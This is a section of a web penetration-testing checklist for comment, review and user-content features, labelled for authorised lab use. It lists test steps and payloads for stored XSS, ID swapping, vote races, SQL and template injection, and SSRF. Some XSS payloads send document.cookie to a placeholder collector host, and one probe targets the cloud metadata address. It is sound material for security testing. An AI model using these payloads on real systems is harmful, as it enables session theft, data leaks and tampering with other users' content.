<!-- status: done -->
## WEB-FXN-17 · Comments / reviews / UGC {#web-fxn-17}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-CLI-01](#web-cli-01) · **🔧 Payload bank** [→03](#web-hunt-03) · [→13](#web-hunt-13) · **Checks** 11 (3×P1, 6×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · user-generated content shown to others — comprehensive, step-by-step. Benign proof only. Tooling: Burp (Proxy/Repeater/Turbo Intruder), a second account, your collector.

### Checks (priority order)

#### 🔴 **P1** Stored XSS in content / markdown / rich-text
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** UGC is rendered to other users.

1. Post a marked payload through EACH rendering path: raw body, markdown image/link, HTML, BBCode.
2. If a sanitizer (DOMPurify etc.) is present, try a known mutation/clobbering gadget for its version.
3. View the content as a different user to confirm execution in their context.

~~~~text
PAYLOAD: <img src=x onerror=fetch('//YOUR-COLLECTOR/'+document.cookie)> · [a](javascript:alert(1)) · a DOMPurify-bypass gadget
~~~~

**Confirm:** the payload executes for another viewer.  
**Escalate:** stored XSS → session theft / ATO.

#### 🔴 **P1** Post / edit / delete as another user (IDOR)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** content operations carry an author/content id.

1. Capture your own edit/delete request; swap the comment/author id to account B's.
2. Confirm you changed/removed content you don't own.

~~~~text
PAYLOAD: POST /comment/{B}/edit · DELETE /comment/{B}
~~~~

**Confirm:** you edit/delete another user's content.  
**Escalate:** integrity / cross-user tamper.

#### 🟠 **P2** Rating / vote manipulation & race
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** votes/ratings are limited per user.

1. Vote once, then replay the vote request to test the per-user cap.
2. Fire parallel votes (Turbo Intruder); vote on your own item.

~~~~text
PAYLOAD: replay POST /review/{id}/vote · parallel ×50
~~~~

**Confirm:** the count exceeds the per-user cap.  
**Escalate:** reputation manipulation.

#### 🟠 **P2** Markdown / link injection & open redirect
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** content supports links/embeds.

1. Inject javascript:/data: links and misleading link text.
2. Post a markdown image/embed pointing at your collector to test server-side unfurl (SSRF) and client fetch.

~~~~text
PAYLOAD: [click](javascript:alert(1)) · ![x](http://YOUR-COLLECTOR)
~~~~

**Confirm:** the link executes, or the embed fetches your URL.  
**Escalate:** XSS / SSRF / phishing.

#### 🟠 **P2** IDOR on draft / private / hidden content
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** content has visibility states (draft, private, pending moderation).

1. Request another user's draft/private/pending items directly by id.
2. Try preview params that may bypass the visibility check.

~~~~text
PAYLOAD: GET /post/{id}?preview=1 · /comment/{hidden-id}
~~~~

**Confirm:** private/draft content is readable.  
**Escalate:** data leak.

#### 🟡 **P3** Mass-assignment (pin / feature / approve)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** create/update binds the request body.

1. Inject is_pinned/approved/author_id/created_at on a comment/review.
2. Re-read the item to confirm the privileged flag stuck.

~~~~text
PAYLOAD: {"body":"x","approved":true,"author_id":<B>}
~~~~

**Confirm:** a privileged content flag persists.  
**Escalate:** moderation bypass / content spoof.

#### 🟠 **P2** Injection in content processed server-side
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** content is reprocessed (notification email, search index, PDF/report).

1. Post an SSTI probe and watch any notification/export for an evaluated result.
2. Try SQLi where the body flows into a query.

~~~~text
PAYLOAD: {{7*7}} · body=' OR SLEEP(5)-- -
~~~~

**Confirm:** the server evaluates the injected content (49 / delay).  
**Escalate:** SSTI → RCE / SQLi.

#### Named exploit chains (disclosed reports + standard UGC techniques)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. HexBrain's corpus is thin on comments/UGC specifically, so these combine the one disclosed report with the standard UGC attack chains. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** Stored XSS in comment / review body (markdown / HTML / emoticon parsing) · H1 #429298 (Chaturbate)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** comment/review rendering mishandles markdown, HTML, BBCode, or emoticon syntax.

1. Post a marked payload through each rendering path (raw HTML, markdown image/link, custom emoticon).

~~~~text
PAYLOAD: [a](javascript:fetch('//YOUR-COLLECTOR/'+document.cookie)) · emoticon/markdown image with an onerror sink
~~~~

**Confirm:** it executes when another user/staff views the content.  
**Impact:** stored XSS → session theft.

#### 🟠 **P2** Hard-coded API key leaked via the embed / UGC feature · H1 #2353237 (Reddit, 238 votes)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a link-embed/unfurl feature ships a key in client code.

1. Read the front-end for an embedded service key (e.g. EMBEDLY_KEY).

**Confirm:** a live third-party key is exposed client-side.  
**Impact:** quota abuse / provider access.

#### 🟠 **P2** SSRF / blind request via link unfurling or preview
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** posting a URL makes the server fetch it to build a preview.

1. Post a comment linking http://169.254.169.254/... or your collector.

**Confirm:** the server fetches internal metadata or pings you.  
**Impact:** SSRF.
